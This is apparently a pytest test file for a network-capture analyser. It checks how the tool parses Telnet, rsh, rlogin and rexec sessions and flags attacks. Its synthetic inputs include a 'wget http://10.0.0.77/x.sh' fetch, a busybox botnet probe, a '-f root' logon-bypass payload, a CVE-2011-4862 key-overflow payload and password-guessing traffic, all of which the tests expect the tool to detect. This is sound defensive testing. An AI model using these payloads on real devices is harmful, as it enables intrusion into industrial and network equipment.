"""--telnet: the dialog without its option negotiation: logons with their
outcome, commands as they were typed, what a device says it is, and what attacks
the service."""

from __future__ import annotations

import time

import pytest
from ot_talk import CLIENT, DEVICE, OTHER, save, tcp
from scapy.all import rdpcap

from pcapper import telnet
from pcapper.creds import analyze_creds
from pcapper.r_services import RemoteShell
from pcapper.reporting import render_telnet_summary
from pcapper.telnet import analyze_telnet, negotiates
from pcapper.utils import to_serializable

PUBLIC = "93.184.216.34"
WILL_ECHO, DO_ECHO = b"\xff\xfb\x01", b"\xff\xfd\x01"
OPENED = [("d", b"\xff\xfd\x18\xff\xfd\x27"), ("c", b"\xff\xfb\x18\xff\xfb\x27"), ("d", b"\xff\xfa\x18\x01\xff\xf0"),
          ("c", b"\xff\xfa\x18\x00xterm\xff\xf0"), ("d", WILL_ECHO), ("c", DO_ECHO)]


def _keys(text: str, echo: bool = True, enter: bytes = b"\r\0") -> list[tuple[str, bytes]]:
    """Typed one key after the other, each sent back by the server."""
    said: list[tuple[str, bytes]] = []
    for char in text:
        said.append(("c", char.encode("latin-1")))
        if echo:
            said.append(("d", b"\x08 \x08" if char in "\b\x7f" else char.encode("latin-1")))
    return said + [("c", enter), ("d", b"\r\n")]


def _logon(user: str = "ann", answer: bytes = b"Welcome to HMI-1\r\nann@hmi:~$ ") -> list[tuple[str, bytes]]:
    return [("d", b"\r\nTest OS 1.0 (hmi)\r\n\r\nlogin: "), *_keys(user), ("d", b"Password: "), *_keys("made-up", echo=False), ("d", answer)]


def _line(user: str, password: str, answer: bytes) -> list[tuple[str, bytes]]:
    return [("d", b"login: "), ("c", user.encode() + b"\r\n"), ("d", b"Password: "), ("c", password.encode() + b"\r\n"), ("d", b"\r\n" + answer)]


def _read(tmp_path, *talks: list, name: str = "talk.pcap"):
    return analyze_telnet(save(tmp_path, *talks, name=name), show_status=False)


def _titles(summary):
    return [(item["severity"], item["summary"], item.get("src"), item.get("dst"), item.get("attack")) for item in summary.detections]


def test_a_session_typed_key_by_key(tmp_path) -> None:
    said = OPENED + _logon() + _keys("lx\x7fs -a") + [("d", b"a  b\r\nann@hmi:~$ ")] + _keys("exit")
    summary = _read(tmp_path, tcp(23, said))
    login, = summary.logins
    assert (login.account, login.secret, login.accepted, login.client, login.server) == ("ann", "made-up", True, CLIENT, DEVICE)
    assert [(row.command, row.account) for row in summary.commands] == [("ls -a", "ann"), ("exit", "ann")]
    logon, = summary.logons
    assert (logon.account, logon.logon, logon.command_count, dict(logon.terminals)) == ("ann", "accepted", 2, {"xterm": 1})
    server, = summary.servers
    assert (server.banner, server.welcome) == ("Test OS 1.0 (hmi)", "Welcome to HMI-1")
    assert {"terminal type", "echo"} <= set(server.options)
    assert _titles(summary) == [("low", "Session without encryption", CLIENT, DEVICE, None)]
    text = render_telnet_summary(summary)
    assert "ls -a" in text and "Test OS 1.0 (hmi)" in text and "made-up" not in text
    exported = str(to_serializable(summary))
    assert "ls -a" in exported and "made-up" not in exported and "made-up" not in repr(summary)  # --creds tells it


def test_the_packets_of_logins_and_commands(tmp_path) -> None:
    summary = _read(tmp_path, tcp(23, _line("ann", "made-up", b"$ ") + [("c", b"id\r\n")]))
    assert (summary.logins[0].packet, summary.commands[0].packet) == (7, 9) and summary.telnet_packets == 6


@pytest.mark.parametrize(("answer", "accepted"), [
    (b"Login incorrect\r\nlogin: ", False), (b"% Authentication failed\r\n\r\nUsername: ", False), (b"Last login: Mon Jan 1 from a\r\n$ ", True),
    (b"Last failed login: Mon Jan 1 from a\r\n# ", True), (b"Switch>", True), (b"login: ", False), (b"\r\n", None),
])
def test_the_answer_to_a_password(tmp_path, answer, accepted) -> None:
    assert _read(tmp_path, tcp(23, _line("ann", "made-up", answer))).logins[0].accepted is accepted


def test_two_attempts_and_the_logon_behind_them(tmp_path) -> None:
    said = _line("ann", "made-up-1", b"Login incorrect\r\n") + _line("ann", "made-up-2", b"$ ")
    summary = _read(tmp_path, tcp(23, said))
    assert [(login.secret, login.accepted) for login in summary.logins] == [("made-up-1", False), ("made-up-2", True)]
    assert (summary.logons[0].logon, summary.logons[0].attempt_count) == ("accepted", 2)


def test_passwords_inside_a_session(tmp_path) -> None:
    said = OPENED + _logon(answer=b"Router>") + _keys("enable") + [("d", b"Password: ")] + _keys("made-up-2", echo=False) + [("d", b"Router#")]
    said += _keys("passwd") + [("d", b"New password: ")] + _keys("made-up-3", echo=False) + [("d", b"Router#")] + _keys("made-up-4", echo=False)
    summary = _read(tmp_path, tcp(23, said))
    assert [(login.account, login.about, login.accepted) for login in summary.logins] == [("ann", "", True), ("enable", "enable", True)]
    assert [row.command for row in summary.commands] == ["enable", "passwd", "(a new password)", "(typed without an echo)"]
    assert "made-up" not in render_telnet_summary(summary)


def test_what_the_server_completed_or_recalled(tmp_path) -> None:
    said = OPENED + _logon(answer=b"hmi$ ") + [("c", b"sh"), ("d", b"sh"), ("c", b"\t"), ("d", b"ow"), ("c", b"\r\0"), ("d", b"\r\nhmi$ "),
                                              ("c", b"\x1b[A"), ("d", b"show"), ("c", b"\r\0")]
    assert [row.command for row in _read(tmp_path, tcp(23, said)).commands] == ["show", "show"]


def test_commands_cut_by_the_negotiation(tmp_path) -> None:
    said = _line("ann", "made-up", b"$ ") + [("c", b"l\xff"), ("c", b"\xf1s\r\n")]  # a NOP in two segments
    assert [row.command for row in _read(tmp_path, tcp(23, said)).commands] == ["ls"]


def test_guessing(tmp_path) -> None:
    vain = [tcp(23, _line("admin", f"made-up-{n}", b"Login incorrect\r\nlogin: "), sport=40_000 + n, at=1_600_000_000.0 + 20 * n) for n in range(10)]
    summary = _read(tmp_path, *vain)
    assert _titles(summary)[0] == ("high", "Telnet password guessing", CLIENT, DEVICE, "T1110.001")
    assert "10 logons with 10 different passwords as admin: 10 refused" in summary.detections[0]["details"]
    won = tcp(23, _line("admin", "made-up", b"# "), sport=41_000, at=1_600_000_300.0)
    assert _titles(_read(tmp_path, *vain, won, name="won.pcap"))[0][:2] == ("critical", "Telnet password guessing, one accepted")


@pytest.mark.parametrize(("name", "answer", "expected"), [
    (b"-f root", b"Last login: Mon\r\nroot@hmi:~# ", ("critical", "Telnet logon bypassed")), (b"-fadm", b"login: ", ("high", "Telnet logon bypass tried")),
    (b"ann", b"Password: ", None),
])
def test_an_account_that_is_an_option(tmp_path, name, answer, expected) -> None:
    said = OPENED + [("c", b"\xff\xfa\x27\x00\x00USER\x01" + name + b"\xff\xf0"), ("d", answer)]
    found = [item for item in _titles(_read(tmp_path, tcp(23, said))) if "bypass" in item[1]]
    assert found == ([(*expected, CLIENT, DEVICE, "T1210")] if expected else [])


@pytest.mark.parametrize(("size", "answer", "title"), [(300, b"\x90\x01\x02\x03", "Telnet key overflow answered"), (300, b"", "Telnet key overflow"), (8, b"", None)])
def test_a_key_that_is_too_long(tmp_path, size, answer, title) -> None:
    said = OPENED + [("c", b"\xff\xfa\x26\x07" + b"\x41" * size + b"\xff\xf0")] + ([("d", answer), ("c", b"\x80" * 90)] if answer else [])
    found = [item for item in _read(tmp_path, tcp(23, said)).detections if "overflow" in item["summary"]]
    assert [item["summary"] for item in found] == ([title] if title else []) and all("CVE-2011-4862" in item["details"] for item in found)


def test_commands_with_a_meaning_of_their_own(tmp_path) -> None:
    fetch = "wget http://10.0.0.77/x.sh"
    typed = _read(tmp_path, tcp(23, OPENED + _logon() + _keys(fetch)))
    assert _titles(typed)[0] == ("warning", "Curl or wget command", CLIENT, DEVICE, "T1105") and "from" not in typed.detections[0]
    sent = _read(tmp_path, tcp(23, _line("ann", "made-up", b"$ ") + [("c", fetch.encode() + b"\r\n")]), name="sent.pcap")
    assert sent.detections[0]["from"] == "Commands"  # which reads it in one segment, too
    probe = _read(tmp_path, tcp(23, _line("ann", "made-up", b"$ ") + [("c", b"/bin/busybox ECCHI\r\n")]), name="probe.pcap")
    assert ("high", "Botnet probe over Telnet", CLIENT, DEVICE, "T1059.004") in _titles(probe)


def test_from_the_internet(tmp_path) -> None:
    inside = _read(tmp_path, tcp(23, _line("ann", "made-up", b"$ "), client=PUBLIC))
    assert _titles(inside)[0] == ("high", "Telnet logon from the internet", PUBLIC, DEVICE, "T1133")
    answered = _read(tmp_path, tcp(23, [("d", b"login: ")], client=PUBLIC), name="answered.pcap")
    assert _titles(answered) == [("warning", "Telnet answers the internet", PUBLIC, DEVICE, None)]


def test_a_device_that_lets_nobody_log_on(tmp_path) -> None:
    summary = _read(tmp_path, tcp(23, [("d", WILL_ECHO + b"\r\nPassword required, but none set\r\n")]))
    assert summary.logons[0].logon == "refused" and summary.servers[0].banner == "Password required, but none set"


@pytest.mark.parametrize(("data", "expected"), [
    (WILL_ECHO, True), (WILL_ECHO + b"\xff\xfb\x03Hello\r\n", True), (b"\xff\xfb\x90\x44" + bytes(40), False), (b"\xff\xfb\x18\x80\x81\x82\x83", False),
    (b"login: ", False), (b"\xff\xd8\xff\xe0", False),
])
def test_what_opens_as_telnet_does(data, expected) -> None:
    assert negotiates(data) is expected


def test_telnet_on_another_port_and_something_else_on_its_own(tmp_path) -> None:
    moved = _read(tmp_path, tcp(4001, OPENED + _logon()))
    assert moved.servers[0].port == 4001 and moved.logins[0].accepted
    other = _read(tmp_path, tcp(23, [("c", b"GET / HTTP/1.1\r\nHost: a\r\n\r\n"), ("d", b"\x89PNG\r\n\x1a\n" + bytes(range(128, 200)))], device=PUBLIC),
                  name="other.pcap")
    assert other.session_count == 0 and _titles(other) == [("warning", "Something other than Telnet on port 23", CLIENT, PUBLIC, "T1571")]
    assert _read(tmp_path, tcp(2323, [("c", b"\x80\x81" * 9), ("d", b"\x90\x91" * 9)]), name="noise.pcap").session_count == 0


def test_an_encrypted_session_ends_what_can_be_read(tmp_path) -> None:
    said = OPENED + [("c", b"\xff\xfa\x26\x03\x00\xff\xf0"), ("c", b"\x99\x98"), ("d", b"login: ")]
    summary = _read(tmp_path, tcp(23, said))
    assert summary.session_count == 1 and not summary.commands and not summary.logins and not summary.detections


def test_limits_are_told(tmp_path, monkeypatch) -> None:
    monkeypatch.setattr(telnet, "_MAX_SESSIONS", 1)
    monkeypatch.setattr(telnet, "_MAX_COMMANDS", 1)
    said = _line("ann", "made-up", b"$ ") + [("c", b"id\r\n"), ("d", b"$ "), ("c", b"ls\r\n")]
    summary = _read(tmp_path, *(tcp(23, said, sport=40_000 + n) for n in range(2)))
    assert summary.session_count == 1 and len(summary.commands) == 1
    assert any("PCAPPER_MAX_TELNET_SESSIONS" in error for error in summary.errors) and any("PCAPPER_MAX_TELNET_COMMANDS" in error for error in summary.errors)


def test_packets_held_in_memory_give_the_same_summary(tmp_path) -> None:
    from_disk = _read(tmp_path, tcp(23, OPENED + _logon()))
    path = tmp_path / "talk.pcap"
    assert analyze_telnet(path, show_status=False, packets=list(rdpcap(str(path)))) == from_disk


def test_several_captures_as_one(tmp_path) -> None:
    from pcapper.rollup import merge_generic_rollup_summaries

    merged = merge_generic_rollup_summaries([
        _read(tmp_path, tcp(23, _line("ann", "made-up", b"$ ") + [("c", b"id\r\n")], device=device, at=1_600_000_000.0 + 50 * n), name=f"{n}.pcap")
        for n, device in enumerate((DEVICE, DEVICE, OTHER))])
    assert sorted((row.server, row.session_count, row.command_count) for row in merged.logons) == [(OTHER, 1, 1), (DEVICE, 2, 2)]
    assert all(row.max_seconds < 20 for row in merged.logons)  # not the time between the captures
    assert len(merged.commands) == 3 and "all captures (3)" in render_telnet_summary(merged)


# ---- rexec, rlogin and rsh ----------------------------------------------------


def _sh(*fields: str, answer: bytes = b"\0", port: int = 514, sport: int = 1022, **how) -> list:
    said = [("c", b"".join(field.encode() + b"\0" for field in fields)), ("d", answer)]
    return tcp(port, said, sport=sport, **how)


def test_a_command_over_rsh(tmp_path) -> None:
    summary = _read(tmp_path, _sh("1021", "ann", "root", "ls /etc", answer=b"\0passwd\n"))
    assert [(row.account, row.logon, row.server_port, row.command_count) for row in summary.logons] == [("root", "accepted", 514, 1)]
    assert [(row.account, row.command) for row in summary.commands] == [("root", "ls /etc")] and not summary.logins
    assert _titles(summary) == [("high", "Commands run over rsh without a password", CLIENT, DEVICE, "T1021"), ("low", "Session without encryption", CLIENT, DEVICE, None)]
    assert summary.detections[0]["details"].startswith("ann as root: ls /etc; the server trusts the client's address")
    assert "ls /etc" in render_telnet_summary(summary)


def test_other_accounts_and_refusals(tmp_path) -> None:
    summary = _read(tmp_path, _sh("1021", "ann", "bob", "date"))
    assert [item["severity"] for item in summary.detections] == ["warning", "low"]
    summary = _read(tmp_path, _sh("0", "ann", "root", "date", answer=b"\1Permission denied.\n"), name="refused.pcap")
    assert _titles(summary)[0][:2] == ("low", "rsh without a password refused") and "Permission denied." in summary.detections[0]["details"]
    assert [row.logon for row in summary.logons] == ["refused"]


def test_a_command_that_never_ends_is_read_in_time() -> None:
    """One byte a packet."""
    client = (CLIENT, 1022)
    shell = RemoteShell(client, (DEVICE, 514))
    begin = time.perf_counter()
    shell.says(client, b"0\0ann\0root\0", (1, 0.0))
    for number in range(60_000):
        shell.says(client, b"a", (number, 0.0))
    assert time.perf_counter() - begin < 4 and not shell.commands
    shell.says(client, b"\0", (60_000, 0.0))
    assert [(row.account, row.command[:3]) for row in shell.commands] == [("root", "aaa")]


def test_a_password_for_rexec(tmp_path) -> None:
    path = save(tmp_path, _sh("1021", "ann", "made-up", "date", port=512, sport=40_000))
    (login,) = analyze_telnet(path, show_status=False).logins
    assert (login.account, login.secret, login.accepted, login.about) == ("ann", "made-up", True, "rexec")
    assert [(hit.kind, hit.username, hit.secret) for hit in analyze_creds(path, show_status=False).hits] == [("rexec Login", "ann", "made-up")]
    assert "made-up" not in str(_titles(analyze_telnet(path, show_status=False)))


@pytest.mark.parametrize("opened", [True, False])
def test_a_dialog_over_rlogin(tmp_path, opened) -> None:
    """Its clients use a port below 1024, like a server's: the numbers of the service tell."""
    said = [("c", b"\0"), ("c", b"ann\0bob\0xterm/38400\0"), ("d", b"\0"), ("d", b"Welcome\r\nbob@hmi:~$ "), *_keys("date"), ("d", b"bob@hmi:~$ ")]
    summary = _read(tmp_path, tcp(513, said, sport=1020, opened=opened))
    assert [(row.client, row.account, row.logon, dict(row.terminals)) for row in summary.logons] == [(CLIENT, "bob", "accepted", {"xterm": 1})]
    assert [(row.account, row.command) for row in summary.commands] == [("bob", "date")]
    assert _titles(summary)[0][:2] == ("warning", "Logon over rlogin without a password")


def test_rlogin_that_asks_for_a_password(tmp_path) -> None:
    said = [("c", b"\0ann\0bob\0xterm/38400\0"), ("d", b"\0"), ("d", b"Password: "), *_keys("made-up", echo=False), ("d", b"Welcome\r\nbob@hmi:~$ ")]
    summary = _read(tmp_path, tcp(513, said, sport=1020))
    assert [(login.account, login.secret, login.accepted) for login in summary.logins] == [("bob", "made-up", True)]
    assert [item["summary"] for item in summary.detections] == ["Session without encryption"]


def test_rlogin_that_began_before_the_capture(tmp_path) -> None:
    said = [("d", b"bob@hmi:~$ "), *_keys("./run.sh"), ("d", b"done\r\nbob@hmi:~$ ")]
    summary = _read(tmp_path, tcp(513, said, sport=1020, opened=False))
    assert [row.command for row in summary.commands] == ["./run.sh"] and [row.logon for row in summary.logons] == ["none"]


def test_syslog_over_tcp_is_no_remote_shell(tmp_path) -> None:
    summary = _read(tmp_path, tcp(514, [("c", b"<13>Jan  1 00:00:00 host app: text\n")] * 3))
    assert (summary.session_count, summary.others, summary.detections) == (0, [], [])
